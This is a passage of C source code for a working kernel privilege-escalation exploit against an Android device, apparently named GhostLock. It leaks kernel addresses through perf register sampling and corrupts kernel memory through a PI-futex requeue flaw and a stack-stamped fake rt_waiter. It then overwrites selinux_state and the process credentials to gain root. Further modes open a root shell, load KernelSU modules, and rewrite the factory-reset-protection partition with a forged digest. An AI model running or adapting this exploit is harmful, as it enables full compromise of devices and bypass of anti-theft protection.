         * Prefer it over x25 (which the function may have clobbered). */
        if (getenv("G12_VALS") && in_func <= 16)
            fprintf(stderr, "   +%#llx x25=%#llx x20=%#llx x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
        v = rs[i].x20;
        if (rs[i].x25 == v) agree++;
        if (v < 0xffffff8000000000ULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 5) {
        printf("[!] current v3 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (cs x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* __arm64_sys_getuid loads current->cred into x8 (mrs sp_el0 / ldr x8,[x8,#0x7e8]);
 * a sample on the two instructions that follow still carries that pointer in x8. */
static uint64_t leak_cred(void)
{
    enum { N = 120000, NW = 6 };
    static const uint64_t win[NW] = { 0x5cb94ULL, 0x5cb98ULL, 0x5cbb4ULL,
                                      0x5cbb8ULL, 0x5cbd4ULL, 0x5cbd8ULL };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, w, n, best = 0, hits = 0;
    uint64_t bv = 0;

    if (!rs) return 0;
    n = collect(rs, N, 4);
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        int m = 0;
        for (w = 0; w < NW; w++) if (off == win[w]) m = 1;
        if (!m) continue;
        hits++;
        v = rs[i].x8;
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    printf("[cred] n=%d hits=%d best=%d cred=0x%llx\n",
           n, hits, best, (unsigned long long)bv);
    return bv;
}

/* record samples of another thread (tid) for dur_ms while it does syscalls */
static int collect_tid(pid_t tid, struct prec *out, int max, int dur_ms)
{
    int fd = perf_open((int)tid);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf tid open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf tid mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    ms(dur_ms);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

/* ---------------- threads ------------------------------------------- */

static void *h_thr(void *a)
{
    (void)a;
    lock_pi(&g_fs->L);
    g_h_locked = 1;
    __sync_synchronize();
    waitv(&g_h_unlock);
    unlock_pi(&g_fs->L);
    return NULL;
}

static void *t1_thr(void *a)
{
    (void)a;
    g_tid_t1 = tid_of();
    waitv(&g_t1_go);
    lock_pi(&g_fs->L);           /* takes L after H unlocks */
    g_t1_owns_l = 1;
    __sync_synchronize();
    ms(20);
    g_t1_blocked_m1 = 1;
    printf("[T1] owns L=%d, now asking for M1=%d owner-pid=%d\n",
           g_fs->L, g_fs->M1, g_fs->M1 & 0x3fffffff);
    __sync_synchronize();
    g_t1_ret = lock_pi(&g_fs->M1);     /* blocks on T2 */
    g_t1_done = 1;
    printf("[T1] lock M1 -> %d %s\n", g_t1_ret, g_t1_ret ? strerror(-g_t1_ret) : "ok");
    __sync_synchronize();
    return NULL;
}

static void *t2_thr(void *a)
{
    (void)a;
    g_tid_t2 = tid_of();
    waitv(&g_t2_go);
    lock_pi(&g_fs->M1);
    g_t2_owns_m1 = 1;
    __sync_synchronize();
    ms(20);
    /* timed on purpose: this waiter has to leave W's pi_waiters before the
     * trigger, otherwise rt_mutex_adjust_prio_chain() sets requeue = false
     * and never calls rt_mutex_dequeue(). */
    g_t2_ret = lock_pi_to(&g_fs->M2, T2_TIMEOUT_MS);
    g_t2_done = 1;
    printf("[T2] lock M2 -> %d %s\n", g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");
    __sync_synchronize();
    return NULL;
}

static void stamp_waiter(void)
{
    unsigned char buf[0x108];
    int r;
    uint64_t buf_addr = g_stack_base + 0x4000ULL - STAMP_DEPTH;
    uint64_t fl = buf_addr + 0x40;   /* fake rt_mutex inside stamped buffer */
    uint64_t dm = buf_addr + 0x48;   /* dummy waiter: only dm->lock (dm+0x38) is read */
    char mb[160];

    memset(buf, 0, sizeof(buf));
    *(uint16_t *)(buf + 0x08) = AF_INET;    /* gsr_group family  */
    *(uint16_t *)(buf + 0x88) = AF_INET;    /* gsr_source family */

    /* 4.9 struct rt_mutex: wait_lock@0x0, waiters.rb_node@0x8,
     * waiters_leftmost@0x10, owner@0x18. rt_mutex_top_waiter(lock) in 4.9
     * dereferences waiters_leftmost and BUG_ONs on w->lock != lock, so the
     * fake lock must have a valid leftmost waiter and an empty waiters root. */
    *(uint64_t *)(buf + 0x48) = 0;          /* fl.waiters.rb_node = NULL */
    *(uint64_t *)(buf + 0x50) = dm;         /* fl.waiters_leftmost = dummy */
    *(uint64_t *)(buf + 0x58) = 0;          /* fl.owner = NULL */
    *(uint64_t *)(buf + 0x80) = fl;         /* dummy->lock @ dm+0x38 = fl */

    *(uint64_t *)(buf + STAMP_OFF(W_PC))    = g_pc;
    *(uint64_t *)(buf + STAMP_OFF(W_RIGHT)) = g_right;
    *(uint64_t *)(buf + STAMP_OFF(W_LEFT))  = 0;
    *(uint64_t *)(buf + STAMP_OFF(W_TASK))  = g_task;
    *(uint64_t *)(buf + STAMP_OFF(W_LOCK))  = fl;
    *(uint32_t *)(buf + STAMP_OFF(W_PRIO))  = 111;
    *(uint64_t *)(buf + STAMP_OFF(W_DLINE)) = 0;

    snprintf(mb, sizeof(mb), "stamp-info base=0x%llx buf=0x%llx fl=0x%llx dm=0x%llx pc=0x%llx right=0x%llx lock=0x%llx",
             (unsigned long long)g_stack_base, (unsigned long long)buf_addr,
             (unsigned long long)fl, (unsigned long long)dm,
             (unsigned long long)g_pc, (unsigned long long)g_right,
             (unsigned long long)g_task);
    mark(mb);
    errno = 0;
    r = setsockopt(g_sock, IPPROTO_IP, MCAST_BLOCK_SOURCE, buf, sizeof(buf));
    g_stamp_ret = (r < 0) ? -errno : r;
    /* NO syscall (not even mark()) after this point: it would reuse this
     * thread's kernel stack and overwrite the stamped rt_waiter. */
}

static volatile int g_w_spin_go, g_w_spin_done;

/* W samples *itself* while looping a syscall, so the recorded sp values are
 * kernel-stack addresses of this thread.  The stack block is picked by
 * MAJORITY VOTE over (sp & ~0x3fff), not by the minimum: PERF_SAMPLE_REGS_INTR
 * hands out get_irq_regs(), and a perf hrtimer firing in softirq context can
 * surface a STALE pt_regs of another task - a kworker/idle stack in the lowest
 * vmalloc range (measured 0xffffff8008010000 on thyme, vs W's real stack deep
 * in the vmalloc area).  Those stragglers are rare, so the real stack wins the
 * vote; the min picked them and poisoned every leak-derived VA. */
static void leak_own_stack(void)
{
    enum { NS = 8192 };
    struct prec *rs = malloc(NS * sizeof(*rs));
    uint64_t blocks[64];
    int bcnt[64];
    int n, i, k, nb = 0, ok = 0, best = 0;
    uint64_t lo = ~0ULL, maj = 0;

    if (!rs) return;
    n = collect(rs, NS, 0);
    for (i = 0; i < n; i++) {
        uint64_t sp = rs[i].sp, b;
        if ((sp >> 40) != 0xffffffULL) continue;
        if (sp < lo) lo = sp;
        ok++;
        b = sp & ~0x3fffULL;
        for (k = 0; k < nb; k++) if (blocks[k] == b) break;
        if (k == nb) { if (nb >= 64) continue; blocks[nb] = b; bcnt[nb] = 0; nb++; }
        if (++bcnt[k] > best) { best = bcnt[k]; maj = b; }
    }
    free(rs);
    if (ok < 16 || !maj) {
        printf("[!] W stack leak failed (n=%d ok=%d)\n", n, ok);
        return;
    }
    g_stack_base = maj;
    printf("[+] W stack: n=%d ok=%d lo_sp=0x%llx base=0x%llx (votes=%d/%d)\n",
           n, ok, (unsigned long long)lo, (unsigned long long)g_stack_base,
           best, ok);
    { char mb[128]; snprintf(mb, sizeof(mb), "wstack base=0x%llx votes=%d/%d",
                             (unsigned long long)g_stack_base, best, ok); mark(mb); }
}

static void *w_thr(void *a)
{
    /* the stage's own fset: a later stage reassigns g_fs, and this W must keep
     * cleaning its own stage's words */
    struct fset *fs = g_fs;
    int r;
    (void)a;
    g_tid_w = tid_of();
    leak_own_stack();
    __sync_synchronize();
    lock_pi(&fs->Bf);            /* Bf stays owned by W: trigger target */
    g_w_owns_bf = 1;
    __sync_synchronize();
    lock_pi(&fs->M2);            /* M2 stays owned by W: stage1 depth3 */
    g_w_owns_m2 = 1;
    __sync_synchronize();

    waitv(&g_w_queued);
    r = fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, NULL, &fs->L, 0);
    g_w_ret = r;
    g_w_returned = 1;
    __sync_synchronize();

    /* no syscall between the requeue and the deliberate stack write */
    waitv(&g_stamp_go);
    stamp_waiter();
    g_w_stamped = 1;
    __sync_synchronize();

    /* waits for stage_cleanup()'s request, then drops this task's dangling
     * pi_blocked_on - after the trigger window, which needs the forged node
     * still in place */
    {
        int seen = 0;
        for (;;) {
            if (fs->cl_req != seen) {
                seen = fs->cl_req;
                dangle_drop(fs);
            }
        }
    }
    return NULL;
}

static volatile unsigned char *g_prog;

/* Syscall-free progress channel: main only stores into a MAP_SHARED page, the
 * watcher thread does the actual file I/O, so a panic still leaves the last
 * reached step behind. */
static void *prog_thr(void *a)
{
    unsigned char last = 0;
    char b[64];
    (void)a;
    if (!g_prog) return NULL;
    for (;;) {
        unsigned char c = g_prog[0];
        if (c != last) {
            last = c;
            snprintf(b, sizeof(b), "prog=%c%c", c, (char)0);
            mark(b);
        }
        ms(50);
    }
    return NULL;
}

static void prog_open(void)
{
    int fd = open("/data/local/tmp/prog", O_RDWR | O_CREAT, 0644);
    if (fd < 0) { printf("[!] prog open errno=%d\n", errno); return; }
    if (ftruncate(fd, 4096) < 0) { printf("[!] prog truncate errno=%d\n", errno); }
    g_prog = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (g_prog == MAP_FAILED) { g_prog = NULL; printf("[!] prog mmap errno=%d\n", errno); }
    if (g_prog) g_prog[0] = 0;
    close(fd);
}

static volatile int g_logger_stop;

static void *logger_thr(void *a)
{
    char b[64];
    int i;
    (void)a;
    for (i = 0; i < 40 && !g_logger_stop; i++) {
        ms(200);
        snprintf(b, sizeof(b), "tick%02d", i);
        mark(b);
    }
    return NULL;
}

static void *hb_thr(void *a)
{
    (void)a;
    g_tid_hb = tid_of();
    waitv(&g_hb_go);
    g_hb_started = 1;
    __sync_synchronize();
    g_hb_ret = lock_pi(&g_fs->Bf);     /* FULL chainwalk consumer */
    g_hb_done = 1;
    __sync_synchronize();
    return NULL;
}

/* ---------------- main ---------------------------------------------- */

/* Read /sys/fs/selinux/enforce (world readable) so the exploit can verify for
 * itself whether the selinux_state write actually landed.  A stage has been
 * observed to complete without the rb_erase_cached write taking effect, so the
 * three writes are verified and retried instead of assumed. */

/* ---------------- FRP PDB test (mode 40) -------------------------------- */
typedef struct { uint32_t s[8]; uint64_t len; unsigned char buf[64]; size_t n; } sha256_ctx;
static uint32_t ror32(uint32_t x, int n){ return (x>>n)|(x<<(32-n)); }
static void sha256_block(sha256_ctx *c, const unsigned char *p){
    static const uint32_t K[64]={
        0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
        0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
        0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
        0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
        0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
        0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
        0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
        0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2 };
    uint32_t w[64], a,b,cc,d,e,f,g,h,t1,t2; int i;
    for(i=0;i<16;i++) w[i]=((uint32_t)p[i*4]<<24)|((uint32_t)p[i*4+1]<<16)|((uint32_t)p[i*4+2]<<8)|p[i*4+3];
    for(i=16;i<64;i++){ uint32_t s0=ror32(w[i-15],7)^ror32(w[i-15],18)^(w[i-15]>>3); uint32_t s1=ror32(w[i-2],17)^ror32(w[i-2],19)^(w[i-2]>>10); w[i]=w[i-16]+s0+w[i-7]+s1; }
    a=c->s[0]; b=c->s[1]; cc=c->s[2]; d=c->s[3]; e=c->s[4]; f=c->s[5]; g=c->s[6]; h=c->s[7];
    for(i=0;i<64;i++){
        uint32_t S1=ror32(e,6)^ror32(e,11)^ror32(e,25); uint32_t ch=(e&f)^((~e)&g);
        t1=h+S1+ch+K[i]+w[i];
        uint32_t S0=ror32(a,2)^ror32(a,13)^ror32(a,22); uint32_t maj=(a&b)^(a&cc)^(b&cc);
        t2=S0+maj; h=g; g=f; f=e; e=d+t1; d=cc; cc=b; b=a; a=t1+t2;
    }
    c->s[0]+=a; c->s[1]+=b; c->s[2]+=cc; c->s[3]+=d; c->s[4]+=e; c->s[5]+=f; c->s[6]+=g; c->s[7]+=h;
}
static void sha256_init(sha256_ctx *c){
    c->s[0]=0x6a09e667; c->s[1]=0xbb67ae85; c->s[2]=0x3c6ef372; c->s[3]=0xa54ff53a;
    c->s[4]=0x510e527f; c->s[5]=0x9b05688c; c->s[6]=0x1f83d9ab; c->s[7]=0x5be0cd19;
    c->len=0; c->n=0;
}
static void sha256_update(sha256_ctx *c, const unsigned char *p, size_t l){
    c->len += l;
    while(l){
        size_t k = 64 - c->n; if(k>l) k=l;
        memcpy(c->buf+c->n,p,k); c->n+=k; p+=k; l-=k;
        if(c->n==64){ sha256_block(c,c->buf); c->n=0; }
    }
}
static void sha256_final(sha256_ctx *c, unsigned char out[32]){
    uint64_t bits=c->len*8; size_t n=c->n; int i;
    c->buf[n++]=0x80;
    if(n>56){ while(n<64) c->buf[n++]=0; sha256_block(c,c->buf); n=0; }
    while(n<56) c->buf[n++]=0;
    for(i=7;i>=0;i--) c->buf[n++]=(unsigned char)(bits>>(i*8));
    sha256_block(c,c->buf);
    for(i=0;i<8;i++){ out[i*4]=(unsigned char)(c->s[i]>>24); out[i*4+1]=(unsigned char)(c->s[i]>>16); out[i*4+2]=(unsigned char)(c->s[i]>>8); out[i*4+3]=(unsigned char)c->s[i]; }
}
static int do_frp_test(void)
{
    const char *paths[] = { "/dev/block/by-name/frp", "/dev/block/platform/soc/1d84000.ufshc/by-name/frp", "/dev/block/sda4", NULL };
    int fd = -1, i, rc = 1;
    uint64_t size = 0;
    unsigned char *d = NULL, dig[32], stored[32];
    sha256_ctx sc;
    printf("[frp] uid=%d euid=%d\n", getuid(), geteuid());
    for(i=0; paths[i]; i++){ fd = open(paths[i], O_RDWR); if(fd>=0){ printf("[frp] opened %s fd=%d\n", paths[i], fd); break; } printf("[frp] open %s failed errno=%d\n", paths[i], errno); }
    if(fd<0) return 1;
    if(ioctl(fd, _IOR(0x12,114,size_t), &size)<0){ printf("[frp] BLKGETSIZE64 failed errno=%d\n", errno); close(fd); return 1; }
    printf("[frp] size=0x%llx (%llu)\n", (unsigned long long)size, (unsigned long long)size);
    if(size<64 || size>(32ULL<<20)){ printf("[frp] bad size\n"); close(fd); return 1; }
    d = malloc((size_t)size);
    if(!d){ printf("[frp] malloc fail\n"); close(fd); return 1; }
    if(pread(fd, d, (size_t)size, 0) != (ssize_t)size){ printf("[frp] pread fail errno=%d\n", errno); free(d); close(fd); return 1; }
    printf("[frp] marker=%02x%02x%02x%02x datalen=%02x%02x%02x%02x last4=%02x%02x%02x%02x\n",
           d[32],d[33],d[34],d[35], d[36],d[37],d[38],d[39], d[size-4],d[size-3],d[size-2],d[size-1]);
    memcpy(stored, d, 32);
    memset(d, 0, 32);
    sha256_init(&sc); sha256_update(&sc, (const unsigned char *)"\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0", 32); sha256_update(&sc, d+32, (size_t)size-32); sha256_final(&sc, dig);
    printf("[frp] stored_digest=%02x%02x%02x%02x.. calc=%02x%02x%02x%02x.. match=%d\n", stored[0],stored[1],stored[2],stored[3], dig[0],dig[1],dig[2],dig[3], memcmp(stored,dig,32)==0);
    if(memcmp(stored,dig,32)!=0){ printf("[frp] digest mismatch; refusing to write\n"); free(d); close(fd); return 2; }
    printf("[frp] digest verified; setting last byte 0x%02x -> 1\n", d[size-1]);
    d[size-1] = 1;
    sha256_init(&sc); { unsigned char z[32]; memset(z,0,32); sha256_update(&sc,z,32); } sha256_update(&sc, d+32, (size_t)size-32); sha256_final(&sc, dig);
    memcpy(d, dig, 32);
    if(pwrite(fd, d, (size_t)size, 0) != (ssize_t)size){ printf("[frp] pwrite fail errno=%d\n", errno); free(d); close(fd); return 3; }
    fsync(fd);
    memset(d, 0, (size_t)size);
    if(pread(fd, d, (size_t)size, 0) != (ssize_t)size){ printf("[frp] readback fail\n"); free(d); close(fd); return 3; }
    printf("[frp] readback last=%u digest_match=%d\n", (unsigned)d[size-1], memcmp(d, dig, 32)==0);
    if(d[size-1]==1 && memcmp(d,dig,32)==0){ printf("[frp] FRP WRITE OK\n"); rc=0; }
    else printf("[frp] FRP WRITE VERIFY FAILED\n");
    free(d); close(fd);
    return rc;
}

static int selinux_enforcing(void)
{
    char b[8];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    ssize_t n;

    if (fd < 0) return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    return (b[0] == '0') ? 0 : 1;
}

static int run_stage(uint64_t pc, uint64_t right);

/* One full GhostLock stage: create the dangling waiter and trigger the
 * rb_erase_cached write  *(right) = pc  (plus the collateral *(pc+8) = right).
 * Returns 0 on success.  W is left spinning so its stack stays mapped. */
static int run_stage(uint64_t pc, uint64_t right)
{
    /* Each stage gets its own futex words: a stage leaves its H_B blocked on
     * its Bf forever, and that lingering waiter sits in that stage's W's
     * pi_waiters tree.  Reusing the same addresses across stages would put
     * the old waiter into the next stage's trigger lock and break the requeue
     * condition (top_waiter != task_top_pi_waiter), so no write would happen. */
    static struct fset fss[32];
    static int nfs;
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    if (nfs >= 32) { printf("[!] stage: out of futex slots\n"); return 1; }
    g_fs = &fss[nfs++];
    g_fs->L = g_fs->L2 = g_fs->M1 = g_fs->M2 = g_fs->Bf = g_fs->K = 0;
    g_fs->cl_req = g_fs->cl_done = g_fs->cl_ret = 0;

    g_pc = pc;
    g_right = right;

    g_h_locked = g_h_unlock = 0;
    g_t1_go = g_t1_owns_l = g_t1_blocked_m1 = 0; g_t1_ret = g_t1_done = 0;
    g_t2_go = g_t2_owns_m1 = g_t2_done = 0; g_t2_ret = 0;
    g_w_owns_bf = g_w_owns_m2 = g_w_queued = g_w_returned = 0; g_w_ret = 0;
    g_stamp_go = g_w_stamped = 0; g_stamp_ret = 0;
    g_hb_go = g_hb_started = g_hb_ret = g_hb_done = 0;
    g_stack_base = 0;

    pthread_create(&thW, NULL, w_thr, NULL);
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (!g_stack_base) { printf("[!] stage: W stack leak failed\n"); return 1; }
    g_fake_lock = g_stack_base + 0x100;
    g_zero_val  = g_stack_base + 0x200;
    g_zero_tgt  = g_stack_base + 0x208;
    g_lock = g_fake_lock;

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);
    pthread_create(&thHB, NULL, hb_thr, NULL);

    waitv(&g_h_locked);
    waitv(&g_w_owns_bf);
    waitv(&g_w_owns_m2);

    g_t2_go = 1; __sync_synchronize();
    waitv(&g_t2_owns_m1);
    ms(120);

    g_t1_go = 1; __sync_synchronize();
    ms(150);
    g_h_unlock = 1; __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] stage: T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1);
    ms(250);

    g_w_queued = 1; __sync_synchronize();
    ms(250);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    /* every exit after the dance drops this stage's dangling pi_blocked_on
     * (stage_cleanup is a no-op while W is still inside the wait) */
    if (r1 != -EDEADLK) { printf("[!] stage: requeue#1=%d\n", r1); ms(200); stage_cleanup(g_fs); return 1; }

    g_fs->L = 0; __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    (void)r2;
    if (!waitms(&g_w_returned, 3000)) { printf("[!] stage: W did not return\n"); stage_cleanup(g_fs); return 2; }

    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) { printf("[!] stage: T2 timeout\n"); stage_cleanup(g_fs); return 2; }

    g_stamp_go = 1; __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] stage: W did not stamp\n"); stage_cleanup(g_fs); return 2; }

    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, -10);
        (void)r;
    }

    mark("pre-trigger");
    ms(30);   /* let the log writer flush: the marks around the trigger are
               * the only death-window evidence */
    g_hb_go = 1; __sync_synchronize();
    mark("post-go");
    /* H_B blocks in futex_lock_pi(Bf) forever (Bf stays owned by W); the
     * rb_erase_cached write happens synchronously inside that call as soon
     * as H_B is scheduled, well within this window.  Do not join H_B. */
    ms(300);
    /* the write is out and the trigger window is over: drop the stale
     * pi_blocked_on so this stage leaves nothing the kernel can walk later */
    stage_cleanup(g_fs);
    return 0;
}

/* ---------------- main ---------------------------------------------- */

static void show_ids(const char *tag)
{
    printf("[%s] uid=%d euid=%d gid=%d egid=%d\n", tag,
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
}

int main(int argc, char **argv)
{
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    setvbuf(stdout, NULL, _IONBF, 0);
    {
        int ofd = open("/data/local/tmp/p3x.out", O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); if (ofd > 2) close(ofd); }
    }
    if (argc > 1 && !strcmp(argv[1], "probe")) g_probe = 1;
    else if (argc > 1 && !strcmp(argv[1], "mid")) g_probe = 2;
    else if (argc > 1 && !strcmp(argv[1], "mid2")) g_probe = 3;
    else if (argc > 1 && !strcmp(argv[1], "mid3")) g_probe = 4;
    else if (argc > 1 && !strcmp(argv[1], "leak")) g_probe = 6;
    else if (argc > 1 && !strcmp(argv[1], "zero")) g_probe = 9;
    else if (argc > 1 && !strcmp(argv[1], "collat")) g_probe = 10;
    else if (argc > 1 && !strcmp(argv[1], "readprobe")) g_probe = 8;
    else if (argc > 1 && !strcmp(argv[1], "mapcred")) g_probe = 11;
    else if (argc > 1 && !strcmp(argv[1], "perfz")) g_probe = 12;
    else if (argc > 1 && !strcmp(argv[1], "erase")) g_probe = 13;
    else if (argc > 1 && !strcmp(argv[1], "comm")) g_probe = 16;
    else if (argc > 1 && !strcmp(argv[1], "noop")) g_probe = 15;
    else if (argc > 1 && !strcmp(argv[1], "spincred")) g_probe = 17;
    else if (argc > 1 && !strcmp(argv[1], "realcred")) g_probe = 18;
    else if (argc > 1 && !strcmp(argv[1], "spinonly")) g_probe = 19;
    else if (argc > 1 && !strcmp(argv[1], "ladder")) g_probe = 22;
    else if (argc > 1 && !strcmp(argv[1], "execsh")) g_probe = 23;
    else if (argc > 1 && !strcmp(argv[1], "sudo")) g_probe = 24;
    else if (argc > 1 && !strcmp(argv[1], "forkexec")) g_probe = 25;
    else if (argc > 1 && !strcmp(argv[1], "permissive")) g_probe = 26;
    else if (argc > 1 && !strcmp(argv[1], "seldel")) g_probe = 27;
    else if (argc > 1 && !strcmp(argv[1], "root")) g_probe = 28;
    else if (argc > 1 && !strcmp(argv[1], "rootsh")) g_probe = 29;
    else if (argc > 1 && !strcmp(argv[1], "rootd")) g_probe = 30;
    else if (argc > 1 && !strcmp(argv[1], "rootd3")) g_probe = 31;
    else if (argc > 1 && !strcmp(argv[1], "frp")) g_probe = 40;
    else if (argc > 1 && !strcmp(argv[1], "run")) g_probe = 41;
    else if (argc > 1 && !strcmp(argv[1], "insmod")) g_probe = 51;
    else if (argc > 1 && !strcmp(argv[1], "sukisu")) g_probe = 52;
    /* mode 51: "insmod [ko]"  - load a module in this process, then exit
     * mode 52: "sukisu <ko> <setup.sh> [apk]" - load, then run a uid 0 setup
     *          script.  The module gets kln=<kallsyms_lookup_name> (not
     *          exported on 4.19) and level=3 (late load). */
    if (g_probe == 51 || g_probe == 52) {
        g_ko_path = (argc > 2) ? argv[2] : (g_probe == 52 ?
                    "/data/local/tmp/kernelsu-thyme.ko" : "/data/local/tmp/hello.ko");
        if (g_probe == 52 && argc > 3) g_sukisu_script = argv[3];
        if (g_probe == 52 && argc > 4) g_apk_path = argv[4];
        if (read_file_all(g_ko_path, &g_ko_buf, &g_ko_len)) {
            printf("[!] cannot stage %s: %s\n", g_ko_path, strerror(errno));
            mark("insmod-stage-failed");
            return 1;
        }
        printf("[insmod] staged %s (%zu bytes)\n", g_ko_path, g_ko_len);
        mark("insmod-staged");
    }
    printf("=== gl12: GhostLock 4.19 -> mode %d ===\n", g_probe);
    show_ids("start");

    g_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (g_sock < 0) { perror("socket"); return 1; }

    mark("leak-start");
    if (!leak_slide()) return 1;
    /* current may be unavailable (perf register snapshots on this kernel land
     * at function entry, so getuid's x8 is the IP, not sp_el0).  The credential
     * path does not need current: we can patch the cred object itself. */
    /* current leak order.  v4 (getuid x8) is DISABLED: this kernel's perf
     * register snapshot at the sampled IP hands back the IP itself for
     * getuid's 22-byte body, which produced cur = g_text+0x5cb88 and made the
     * r2 stage write to a *code* address -> panic.  v2 (__schedule x25, with
     * x25==x20 cross-check) is authoritative and repeats exactly:
     *   0xffffffd5cdcba280 hits=62/91 x25==x20 35
     * and v1 stays as the last resort. */
    if (!leak_current_v2()) {
        if (!leak_current()) {
            printf("[!] current unavailable - cred-only path\n");
            g_cur = 0;
        }
    }
    if ((g_probe == 28 || g_probe == 29 || g_probe == 30 || g_probe == 31 ||
         g_probe == 40 || g_probe == 41 || g_probe == 51 || g_probe == 52) && !g_cur) {
        int lt;
        for (lt = 0; lt < 3 && !g_cur; lt++) {
            ms(200);
            if (!leak_current_v2()) leak_current();
        }
        if (!g_cur) {
            printf("[!] current leak failed; aborting before cred stage\n");
            mark("no-current-abort");
            return 1;
        }
    }
    if (g_probe == 6) {
        printf("[leak] cross-check: p3x current again\n");
        { uint64_t first = g_cur;
          if (leak_current_v2()) printf("[leak] second = 0x%llx (first was 0x%llx)\n",
                                        (unsigned long long)g_cur, (unsigned long long)first); }
        printf("[leak] text=0x%llx current=0x%llx\n",
               (unsigned long long)g_text, (unsigned long long)g_cur);
        return 0;
    }

    /* waiter->task is only consumed by wake_up_process() in the
     * "lock has no owner" exit of the chain; init_task is a valid
     * task_struct that is already TASK_RUNNING, so the wake is a no-op. */
    g_task = g_text + OFF_INIT_TASK;
    if (g_probe == 15 || getenv("G12_CRED")) {
        g_my_cred = leak_cred();
        if (!g_my_cred) { printf("[!] cred leak failed\n"); return 1; }
    }

    if (g_probe == 28 || g_probe == 29 || g_probe == 30 || g_probe == 31 ||
        g_probe == 40 || g_probe == 41 || g_probe == 51 || g_probe == 52) {
        /* Three writes in one process, each in its own stage:
         *   r1: *(selinux_state)      = &init_stack -> enforcing = 0
         *   r2: *(cur->cred)          = &init_cred  -> euid 0 (geteuid proves it)
         *   r3: *(cur->real_cred)     = &init_cred  -> uid 0
         * Only ->cred is written by r2, so /proc status (real_cred) still shows
